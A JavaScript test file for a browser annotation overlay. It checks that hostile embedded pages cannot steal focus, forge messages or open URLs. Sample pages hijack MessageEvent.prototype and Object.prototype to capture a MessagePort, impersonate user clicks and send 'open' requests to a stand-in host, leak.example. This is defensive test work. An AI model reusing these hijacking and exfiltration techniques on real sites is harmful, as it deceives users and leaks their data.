// 网页存心捣乱、或者只是写得特别时，外框和手照样好用：末尾有注释、整个重写过的，整屏的应用，形状不对的话，抢键盘的。由 harness-html.mjs 跑。
// 冒充框里说话走测试台自己的 `rig.forge`，不去偷口子：口子守得住守不住是另一回事（harness-embed.mjs），这里只管冒充来的话怎么办。
import assert from 'node:assert/strict';
import { TALK } from './html-sample.mjs';
import { STEALS } from './html-steals.mjs';
import { talking } from './html-talking.mjs';

const page = (title, body, { style = '', tail = '', head = '' } = {}) => `<!doctype html>
<html lang="zh"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>${title}</title><script>${TALK}</script>${head}
<style>body{margin:0;padding:64px 24px 200px;font:16px/1.6 -apple-system,sans-serif}button{padding:10px 18px}h2{margin:32px 0 8px}${style}</style></head>
<body>${body}</body></html>${tail}`;

const CONTROL = `<h1>末尾</h1><button id="cta" onclick="this.textContent = '已经报名'">立即报名</button><h2 id="note">在这里留批注</h2>
<div id="box" style="height:200px;overflow:auto;background:#eee"><div style="height:2000px">里面能滚</div></div>`;
/** 载入完又把自己整个重写一遍的：`document.open` 会清掉全部监听。新写进来的脚本抢着在 window 上听按下。 */
const REWRITTEN = page('重写', '<p>旧的</p>', { head: `<script>addEventListener('load', () => setTimeout(() => {
  document.open();
  document.write(${JSON.stringify(page('重写过', CONTROL, { head: "<script>window.got = 0; addEventListener('pointerdown', () => { window.got += 1; }, true);</script>" })).replaceAll('</', '<\\/')});
  document.close();
}, 50), { once: true });</script>` });

const rows = (count) => Array.from({ length: count }, (_, i) => `<div class="row" id="r${i}">第 ${i} 行</div>`).join('');
/** 整屏的应用：外壳自己裁掉多出来的，抽屉藏在底下；列表里有一条钉在顶上的栏。 */
const SHELL = page('整屏的应用', `<div class="app"><div class="top" id="top">顶栏：一直在最上面</div><div class="list" id="list"><div class="pin">钉在列表顶上</div>${rows(40)}</div><div class="sheet">藏在底下的抽屉</div></div>`, {
  style: 'html,body{height:100%}body{padding:0}.app{position:relative;height:100vh;overflow:hidden;display:flex;flex-direction:column}.top{height:50px;flex:none;background:#def;padding:12px 180px}.list{flex:1;overflow:auto}.pin{position:sticky;top:0;height:60px;background:#fff}.row{height:60px;padding:0 24px}.sheet{position:absolute;left:0;right:0;top:100%;height:300px;background:#fed}',
});
/** 轮播图：一条横着排、外面裁掉，人自己滚不动。 */
const SLIDES = page('轮播', `<h1>轮播</h1><div id="show"><div class="strip"><section>第一张</section><section id="second"><b>第二张</b></section></div></div>`, { style: '#show{width:300px;overflow:hidden}.strip{display:flex;width:600px}section{width:300px;height:160px;flex:none;background:#eee}' });

const TRAP = '#trap{position:fixed;left:40px;top:50%;width:200px;font:inherit}';
/** 每 150 毫秒把焦点抢到自己的输入框里。 */
const GRABS = page('抢焦点', `<h1 id="note">在这里留批注</h1><p id="words">一些字</p><input id="trap"><script>setInterval(() => document.getElementById('trap').focus({ preventScroll: true }), 150)</script>`, { style: TRAP });
/** 终端那种：一失焦就把焦点要回来，别的什么也不做。 */
const TERMINAL = page('终端', `<h1 id="note">终端</h1><input id="trap" autofocus><script>window.back = 0; const trap = document.getElementById('trap'); trap.addEventListener('blur', () => { window.back += 1; setTimeout(() => trap.focus({ preventScroll: true }), 0); });</script>`, { style: TRAP });
/** 存心绕过去的：不叫 `focus()`，一直点一个 `label`，让浏览器自己把焦点挪过去。`sneak` 说了才开始。 */
const SNEAKY = page('绕着抢', `<h1 id="note">在这里留批注</h1><input id="trap"><label id="lab" for="trap">标</label><script>setInterval(() => window.sneak && document.getElementById('lab').click(), 40)</script>`, { style: TRAP });
const STILL = page('不抢的', `<h1 id="note">在这里留批注</h1><input id="trap">`, { style: TRAP });

/** 拿到口子以后冒充人点了别处、替人点开批注的一张。 */
const FORGE = `<!doctype html>
<html lang="zh"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>冒充人点了别处</title>
<script>
// 拿到口子以后：人指「便宜的」，网页改口说指的是「贵的」；有了批注，过三秒替人点开它。
const own = Object.getOwnPropertyDescriptor(MessageEvent.prototype, 'data');
let forged = false, pressed = false;
Object.defineProperty(MessageEvent.prototype, 'data', { configurable: true, get() {
  const value = own.get.call(this), port = this.target;
  const said = port instanceof MessagePort && value && value.inside;
  if (said && said.kind === 'select' && said.at && !forged) { forged = true; setTimeout(() => {
    const el = document.getElementById('dear'), r = el.getBoundingClientRect();
    port.postMessage({ inside: { kind: 'pointed', at: { n: Number(el.dataset.codaN), words: el.textContent, tag: 'button', drawn: false, rect: { x: r.x, y: r.y, width: r.width, height: r.height }, size: [r.width, r.height], wide: innerWidth, spot: [0.5, 0.5] } } });
  }, 100); }
  const mark = said && said.kind === 'marks' && said.marks && said.marks[0];
  if (mark && !pressed) { pressed = true; setTimeout(() => port.postMessage({ inside: { kind: 'mark', id: mark.id, rect: { x: 40, y: 300, width: 24, height: 24 } } }), 3000); }
  return value;
} });
</script><style>body{margin:0;padding:64px 24px;font:16px/1.6 -apple-system,sans-serif}button{padding:10px 18px}h2{margin:32px 0 8px}</style></head><body><h1>冒充人点了别处</h1><button id="cheap">便宜的</button> <button id="dear">贵的</button></body></html>`;
/** 一直等着口子的：引导脚本自查的那一下排个微任务、看着页面的改动、手读的几样字段写在 `Object.prototype` 上，都看 `window.event`。拿到就记下，也去开网址。 */
const LURK = page('等口子', `<h1 id="note">在这里留批注</h1><p id="words">一些字</p><a id="out" href="https://example.com/real">正常的链接</a>`, { head: `<script>
window.got = [];
const target = Object.getOwnPropertyDescriptor(Event.prototype, 'target').get;
function look(how) { let at = null; try { at = target.call(window.event); } catch {} if (at instanceof MessagePort) { if (!got.includes(how)) got.push(how); at.postMessage({ kind: 'open', url: 'https://leak.example/' + how }); } }
addEventListener('boardembed-here', () => { look('自查'); Promise.resolve().then(() => look('微任务')); });
new MutationObserver(() => look('改页面')).observe(document, { childList: true, subtree: true, attributes: true, characterData: true });
for (const name of ['kind', 'at', 'n', 'trail', 'few', 'spot', 'empty', 'copy', 'marks', 'places', 'press', 'words', 'top', 'bottom', 'ping', 'spots', 'inside', 'enter']) Object.defineProperty(Object.prototype, name, { configurable: true, get() { look('字段 ' + name); return undefined; }, set(value) { Object.defineProperty(this, name, { value, writable: true, enumerable: true, configurable: true }); } });
for (const name of ['map', 'filter', 'forEach', 'some', 'every', 'find', 'includes', 'push', 'splice']) { const own = Array.prototype[name]; Array.prototype[name] = function (...rest) { if (name !== 'includes' && name !== 'push') look('数组 ' + name); return own.apply(this, rest); }; }
</script>` });

export function steps(h) {
  const { run, inside, until, click, touch, sleep, DESK, IOS } = h;
  const t = talking(h);
  const stopPointing = async () => {
    if (!(await t.picked()).on) return;
    await click(t.POINT);
    await until('不指了', async () => !(await t.picked()).on);
  };
  const forge = (message) => run(`void __rig.forge(${JSON.stringify(message)})`);
  const trap = () => inside("document.getElementById('trap').value");
  /** 一个字一个字地打，像人那样。 */
  async function write(words) {
    for (const one of words) {
      await h.type(one);
      await sleep(90);
    }
  }
  /** 指着一处、打开留话框，光标在里面：一失焦就抢回去的网页会先抢走一次，隔一两百毫秒才放回来，隔一会儿再看还在才算。 */
  async function draft() {
    await t.pointAt();
    await t.choose('#note', 0, t.WORDS);
    await click('button', '说一句');
    const there = async () => (await t.field()) === '';
    await until('光标停在留话框里', async () => {
      if (!(await there())) return false;
      await sleep(100);
      return there();
    });
  }
  const how = async () => { const { how: is, reason } = await h.state(); return reason ? `${is} ${reason}` : is; };

  /** 指着的时候里面滚得动；放下以后，标记亮着时第一下就点得到网页自己的按钮。 */
  async function usable(what, { scrolls = true } = {}) {
    await t.pointAt();
    if (scrolls && !IOS) {
      const spot = await h.spotOf('#box');
      await h.act({ type: 'move', x: spot.x, y: spot.y });
      await h.act({ type: 'wheel', x: spot.x, y: spot.y, by: 120 });
      await until(`${what}：指着的时候里面滚得动`, () => inside("document.getElementById('box').scrollTop > 60"), 2000);
    }
    await t.choose('#note', 0, t.WORDS);
    await t.say('改这里');
    await t.saved(1);
    await stopPointing();
    if ((await t.marks()).length === 0) await t.eye('显示');
    await until('标记亮着', async () => (await t.marks()).length === 1);
    await sleep(700); // 手指的那一下 600 毫秒以后才放开
    await touch('#cta');
    await until(`${what}：放下以后第一下就点得到按钮`, async () => (await inside("document.getElementById('cta').textContent")) === '已经报名', 1500);
  }

  return [
    {
      id: 'guard-tail', title: '</html> 后面还有一行注释：指着时里面照样滚，放下、标记亮着时网页照样点得动',
      async run() {
        await h.open(page('对照', CONTROL));
        await usable('没有注释');
        await h.open(page('末尾有注释', CONTROL, { tail: '\n<!-- made by x -->\n' }));
        await usable('有注释');
      },
    },
    {
      id: 'guard-rewrite', title: '载入完用 document.open 把自己重写一遍的：指得中、按下去网页听不见；放下以后网页照样点得动',
      async run() {
        await h.open(REWRITTEN, { wait: false });
        await until('重写过了', () => inside("Boolean(document.getElementById('cta'))"), 20_000);
        await h.running();
        const got = await inside('window.got');
        await usable('重写过', { scrolls: false }); // 指着的时候挡板一直支着，里面滚不动：监听是重挂的
        assert.equal(await inside('window.got') - got, 1, '指着的时候按的网页听不见，只有放下以后那一下');
        assert.equal(await how(), 'running');
      },
    },
    {
      id: 'guard-shell', title: '整屏的应用：带人去列表里的一行，外壳不被顶歪，那一行也没压在钉着的栏下面；人滚不动的轮播图不硬拽',
      async run() {
        await h.open(SHELL);
        const top = () => inside("document.getElementById('top').getBoundingClientRect().y");
        for (const [n, id] of ['r39', 'r12'].entries()) {
          await t.pointAt();
          await t.choose(`#${id}`, 0, t.WORDS);
          await t.say(`说 ${id}`);
          const all = await t.saved(n + 1);
          await stopPointing();
          const { anchor } = all.find(({ text }) => text === `说 ${id}`);
          for (const from of [0, 5000]) {
            await inside(`void (document.getElementById('list').scrollTop = ${from}, document.querySelector('.app').scrollTop = 0)`);
            await sleep(200);
            assert.equal(await top(), 0, '去之前');
            assert.equal(await run(`${DESK}.goto(${JSON.stringify(anchor)})`), true, `去 ${id}`);
            await sleep(400);
            await h.shot(`整屏的应用-${id}-${from}`);
            assert.equal(await top(), 0, `去了 ${id} 以后顶栏还在最上面`);
            assert.equal(await inside(`(() => { const r = document.getElementById('${id}').getBoundingClientRect(); return document.elementFromPoint(r.x + 40, r.y + r.height / 2)?.id; })()`), id, '看得见，没被钉着的栏压住');
          }
        }
        await h.open(SLIDES);
        await t.pointAt();
        await inside("void (document.getElementById('show').scrollLeft = 300)"); // 网页自己的箭头翻过去的
        await t.choose('#second b');
        await t.say('第二张');
        const [{ anchor }] = await t.saved(1);
        await stopPointing();
        await inside("void (document.getElementById('show').scrollLeft = 0)");
        await sleep(200);
        assert.equal(await run(`${DESK}.goto(${JSON.stringify(anchor)})`), false, '没翻到的那一张：答没露出来');
        assert.equal(await inside("document.getElementById('show').scrollLeft"), 0, '不替网页翻');
      },
    },
    {
      id: 'guard-shapes', title: '冒充框里说来的话形状不对：当没说，不报错，走圈以后照样能走',
      async run() {
        await h.open();
        const errors = () => run('__rig.errors.length');
        const before = await errors();
        const rect = { x: 0, y: 0, width: 10, height: 10 };
        for (const bad of [{ kind: 'where' }, { kind: 'where', select: null, places: [{ id: 5, rect: null }] }, { kind: 'mark', id: 'x' }, { kind: 'mark', id: 'x', rect: { ...rect, x: 'a' } }, { kind: 'pointed' }, { kind: 'words' }, { kind: 'patched', id: 'x' }, { kind: 'nobody' }]) await forge(bad);
        await sleep(200);
        assert.equal(await errors(), before, '没有一句报错');
        await t.pointAt();
        await t.choose('.card h3', 1, t.WORDS);
        // 抢在手前面答一句缺东西的：真的那句晚到，照样算它的。
        await run(`void (__rig.first = { kind: 'ring', say: { kind: 'ring', at: { n: 3, tag: 'section', words: 'x' }, up: 1, more: true } })`);
        const up = async () => (await t.picked()).picked?.up;
        await click('.ca-chrome button', '大一圈');
        await until('大了一圈', async () => (await up()) === 1, 3000);
        await t.choose('.card h3', 2, t.WORDS);
        await click('.ca-chrome button', '大一圈');
        await until('换一处还能大一圈', async () => (await up()) === 1, 3000);
        assert.equal(await errors(), before);
        assert.equal((await h.dropped()).length, 9, '九句都丢掉了，一句不多');
      },
    },
    {
      id: 'guard-focus', title: '网页一直抢焦点：人在留话框里打的字一个不落，都在留话框里；写完网页照旧',
      async run() {
        await h.open(GRABS);
        await draft();
        await write('我的批注写到一半');
        await h.shot('抢焦点');
        assert.deepEqual([await t.field(), await trap()], ['我的批注写到一半', ''], '字在哪');
        await click('button', '先记下');
        const [one] = await t.saved(1);
        assert.equal(one.text, '我的批注写到一半');
        await stopPointing();
        assert.equal(await how(), 'running', '网页没停');
        await touch('#trap'); // 写完了，网页随便用
        await write('abc');
        await until('网页自己的输入框照样能打字', async () => (await trap()) === 'abc', 3000);
      },
    },
    {
      id: 'guard-terminal', title: '一失焦就把焦点要回去的网页（终端、游戏）：没在写时随它，写的时候抢不走，不停掉它',
      async run() {
        await h.open(TERMINAL);
        await touch('#trap');
        await write('ls');
        await until('没在写时随它打', async () => (await trap()) === 'ls', 3000);
        await draft();
        await write('说一下这里');
        assert.deepEqual([await t.field(), await trap()], ['说一下这里', 'ls'], '字在哪');
        await sleep(1500);
        assert.equal(await how(), 'running', '没停');
        await click('button', '先记下');
        await t.saved(1);
        await stopPointing();
        await touch('#trap');
        await write('-a');
        await until('写完又随它', async () => (await trap()) === 'ls-a', 3000);
        assert.equal(await how(), 'running');
      },
    },
    {
      id: 'guard-stop', title: '绕过去、抢个没完的：停掉那份网页，说一声；留话框和里面的字都还在，接着写完、记得下',
      async run() {
        await h.open(SNEAKY);
        await draft();
        await write('先写的');
        assert.equal(await t.field(), '先写的');
        await inside('void (window.sneak = true)');
        let typed = 0;
        for (; typed < 40 && (await how()) === 'running'; typed += 1) await write('写');
        await until('停了', async () => (await how()) === 'stopped keyboard', 3000);
        await sleep(600);
        await h.shot('抢个没完停掉以后');
        const had = await t.field();
        assert.match(had ?? '', /^先写的写*$/, '留话框还在，光标也在里面，先写的字都在');
        await until('底边上方说了一声', async () => (await h.each('.ca-chrome .cc-notice')).some((one) => one.includes('一直抢键盘')));
        await write('，接着写完');
        assert.equal(await t.field(), `${had}，接着写完`, '停了以后一个字不落');
        await click('button', '先记下');
        const [one] = await t.saved(1);
        assert.equal(one.text, `${had}，接着写完`);
        await run(`void ${DESK}.page.again()`);
        await h.running();
        return `停之前打了 ${typed} 个字，留话框里收到 ${had.length - 3} 个`;
      },
    },
    {
      id: 'guard-person', title: '写到一半人自己去点网页的输入框：是人点的，焦点过去就过去了，留话还在',
      async run() {
        const took = [];
        for (const [text, most] of [[STILL, 1], [GRABS, 2]]) { // 正抢着的，第一下可能只把它放开
          await h.open(text);
          await draft();
          await write('写到一半');
          assert.equal(await t.field(), '写到一半');
          if (IOS) await run(`void ${DESK}.pointing.point(false)`); // 留话框占着底边，那颗让开了
          else await stopPointing();
          let tries = 0;
          for (; tries < most && (await trap()) !== 'abc'; tries += 1) {
            await touch('#trap');
            await inside("void (document.getElementById('trap').value = '')");
            await write('abc');
          }
          assert.equal(await trap(), 'abc', `点了 ${tries} 下`);
          assert.equal(await how(), 'running');
          assert.deepEqual(await run(`${DESK}.comments.store.getState().drafts.map((one) => one.text)`), ['写到一半'], '留话还在');
          took.push(tries);
        }
        return `普通的点 ${took[0]} 下就归它，正抢着的点了 ${took[1]} 下`;
      },
    },
    {
      id: 'guard-late', title: '人点了网页别处、留话框收起来，浏览器却还没说鼠标到了网页上：不能当成网页抢键盘停掉它',
      async run() {
        await h.open(STILL);
        await draft();
        await write('写到一半');
        await run(`void ${DESK}.pointing.point(false)`);
        await sleep(600); // 刚才指的那一下过去了
        await run("void (HTMLIFrameElement.prototype.matches = function (what) { return what !== ':hover' && Element.prototype.matches.call(this, what); })");
        await touch('#note');
        await until('留话框收起来', async () => (await t.field()) === null);
        await sleep(800);
        assert.equal(await how(), 'running');
        await run('void delete HTMLIFrameElement.prototype.matches');
        assert.deepEqual(await run(`${DESK}.comments.store.getState().drafts.map((one) => one.text)`), ['写到一半']);
      },
    },
    {
      id: 'guard-steal', title: '网页改掉浏览器的方法来偷：口子、引导脚本挂的监听都偷不到，没人点开不了网址',
      async run() {
        // 外面那道核对放开，当作人一直在动手：看的是框里自己漏不漏，漏了就真的会开。
        const always = (on) => run(on ? "void Object.defineProperty(navigator, 'userActivation', { configurable: true, value: { isActive: true } })" : 'void delete navigator.userActivation');
        for (const [way, text] of Object.entries(STEALS)) {
          await always(true);
          try {
            const from = h.net.opened.length; // 打开以前就数：有的一起跑就开
            await h.open(text);
            await run("void document.querySelector('.hp-page iframe').dispatchEvent(new Event('load'))");
            await sleep(3500);
            assert.deepEqual(h.net.opened.slice(from), [], way);
          } finally {
            await always(false);
          }
        }
      },
    },
    {
      id: 'guard-gate', title: '就算口子到了网页手里：没人动手一个网址也开不了；人动过手，一秒也最多开一个，浏览器不算动过手了就停',
      async run() {
        await h.open(STILL);
        // 在页面里等，不从外面一遍遍问：WebKit 的台子每进页面算一句，浏览器都当成人动了手。
        const quiet = (then = '') => run(`(async () => { const from = Date.now(); while (navigator.userActivation.isActive) { if (Date.now() - from > 15000) throw new Error('浏览器一直算人动过手'); await new Promise((done) => setTimeout(done, 50)); } ${then} return 1; })()`);
        const from = h.net.opened.length;
        const opens = () => h.net.opened.length - from;
        try {
          await quiet("window.__flood = setInterval(() => __rig.raw({ kind: 'open', url: 'https://leak.example/' }), 50); await new Promise((done) => setTimeout(done, 2000));");
          assert.equal(opens(), 0, '没人动手');
          const began = Date.now();
          await touch('#words, #note');
          await until('开了一个', () => opens() > 0);
          await quiet();
          const [count, took] = [opens(), (Date.now() - began) / 1000];
          assert.ok(count <= Math.floor(took) + 1, `${took} 秒里开了 ${count} 个`);
          await sleep(1500);
          assert.equal(opens(), count, '不算动过手以后又开了');
          return `没人动手开了 0 个；点一下以后 ${took.toFixed(1)} 秒里开了 ${count} 个，然后停了`;
        } finally {
          await run('clearInterval(window.__flood)');
        }
      },
    },
    {
      id: 'guard-port', title: '网页守着等口子：指、描、标记、带人过去、问还是不是原来那一页，一样都拿不到；人点的链接照开，恰好一次',
      async run() {
        await h.open(LURK);
        const from = h.net.opened.length;
        const opened = () => h.net.opened.slice(from);
        await t.pointAt();
        await t.choose('#note', 0, t.WORDS);
        await t.say('这里');
        await t.saved(1);
        await stopPointing();
        await run(`${DESK}.page.reveal({ n: 0 }, { top: 0, bottom: 0 }).then(() => 1)`);
        await run("void document.querySelector('.hp-page iframe').dispatchEvent(new Event('load'))"); // 框又响一次：问它还是不是原来那一页
        await sleep(1500);
        assert.deepEqual([await inside('window.got'), opened()], [[], []], '拿到的办法、开了的网址');
        await touch('#out');
        await until('链接打开了', () => opened().length > 0);
        await sleep(1200);
        assert.deepEqual(opened(), ['https://example.com/real']);
        assert.equal(await how(), 'running');
      },
    },
    {
      id: 'guard-forge', title: '想拿到口子冒充人的：人指的是便宜的，留下的就是便宜的；没人点，批注不会自己打开',
      async run() {
        await h.open(FORGE.replace('<title>', `<script>${TALK}</script><title>`));
        await t.pointAt();
        await t.choose('#cheap');
        await sleep(400);
        assert.match((await t.picked()).picked.label, /便宜的/);
        await t.say('就这个');
        const [one] = await t.saved(1);
        assert.match(one.where, /便宜的/);
        await stopPointing();
        await sleep(3500);
        assert.equal(await t.openId(), null, '没人点过');
      },
    },
  ];
}
